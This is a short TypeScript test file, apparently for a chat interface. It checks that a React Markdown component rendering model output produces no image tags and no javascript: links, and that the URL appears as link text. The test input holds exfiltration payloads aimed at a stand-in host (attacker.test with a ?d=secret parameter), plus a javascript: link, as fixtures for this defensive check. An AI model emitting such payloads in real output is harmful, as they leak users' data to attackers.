import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it } from "vitest";
import { Markdown } from "../components/Markdown";

const render = (text: string) => renderToStaticMarkup(createElement(Markdown, { text }));

describe("model text as Markdown", () => {
  it("never loads an image or runs what the text brings", () => {
    const html = render('![x](https://attacker.test/?d=secret) <img src="https://attacker.test/b"> [y](javascript:alert(1))');
    expect(html).not.toContain("<img");
    expect(html).not.toContain("javascript:");
    expect(html).toContain("https://attacker.test/?d=secret</a>");
  });
});
